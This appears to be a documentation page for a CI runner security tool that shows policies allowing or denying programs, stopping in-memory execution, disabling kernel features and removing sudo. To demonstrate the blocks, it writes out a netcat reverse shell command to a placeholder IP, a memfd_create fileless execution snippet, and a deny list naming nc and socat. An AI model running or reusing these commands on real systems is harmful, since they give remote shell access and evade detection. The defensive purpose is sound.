---
title: Limit programs and the kernel
parent: Examples
nav_order: 2
---

# Limit programs and the kernel

## Allow only some programs

Most malware brings its own program. This list allows what the runner's image has, and nothing that a step downloads or builds:

```yaml
programs:
  allow: ["/usr/*", "/opt/hostedtoolcache/*"]
privileges: { user_namespaces: false }
```

```yaml
- name: Run a downloaded tool
  run: |
    cp /usr/bin/true /tmp/tool # stands for a download
    /tmp/tool
```

The step fails with "Operation not permitted":

| Alert | Step | Program | Detail |
| --- | --- | --- | --- |
| Started a program that the policy doesn't allow (blocked) | Run a downloaded tool | `bash` | `/tmp/tool` |

A narrow list is stronger. `ci-guard suggest --programs` writes one [from earlier runs](policies.md#write-a-policy-from-earlier-runs), and [deploy.yml](https://github.com/georgejenkins/ci-guard/blob/HEAD/examples/central/deploy.yml) is an example. [What a list can't do](../reference/policy-file.md#programs) matters too: `bash`, `python3` and `node` run any script.

## Forbid a few programs

With `deny` alone, everything else can run:

```yaml
programs:
  deny: ["/usr/bin/nc*", "/usr/bin/socat*"]
```

```yaml
- name: Open a reverse shell
  run: nc -e /bin/sh 192.0.2.1 443
```

A link is followed, so the alert has the program's real path:

| Alert | Step | Program | Detail |
| --- | --- | --- | --- |
| Started a program that the policy doesn't allow (blocked) | Open a reverse shell | `bash` | `/usr/bin/nc.openbsd` |

## Stop programs that hide

`hidden-programs` stops programs that run from memory or from a file that was deleted. It is on by default.

```yaml
tetragon: [proxy-only-egress, protect-secrets, hidden-programs, protect-actions]
```

```yaml
- name: Run a program from memory
  run: |
    python3 -c '
    import os
    f = os.memfd_create("tool")
    os.write(f, open("/usr/bin/true", "rb").read())
    os.execv(f"/proc/self/fd/{f}", ["tool"])'
```

| Alert | Step | Program | Detail |
| --- | --- | --- | --- |
| Ran a program in a way that hides what it is (blocked) | Run a program from memory | `bash › python3` | `it ran from memory` |

## Switch off parts of the kernel

Many ways to become root use parts of the kernel that builds rarely need:

```yaml
privileges: { user_namespaces: false, rare_kernel_features: false }
```

```yaml
- name: Create a user namespace
  run: unshare --user true
```

| Alert | Step | Program | Detail |
| --- | --- | --- | --- |
| Used a part of the kernel that the policy turns off (blocked) | Create a user namespace | `bash › unshare` | `a user namespace` |

Chrome then needs `--no-sandbox`. [Parts of the kernel](../reference/policy-file.md#parts-of-the-kernel) says what else stops working.

## Take away `sudo`

In enforce mode, `sudo` doesn't work unless a central policy allows it. Nothing has to be set:

```yaml
- name: Install a package
  run: sudo apt-get install -y cowsay
```

```text
ci-guard: this job's policy doesn't allow sudo.
```

If a job can't do without it, its central policy can have `privileges: { sudo: true }`.

{: .warning }
> A step with `sudo` can switch the rules off. They then only stop programs that don't try to get around them.
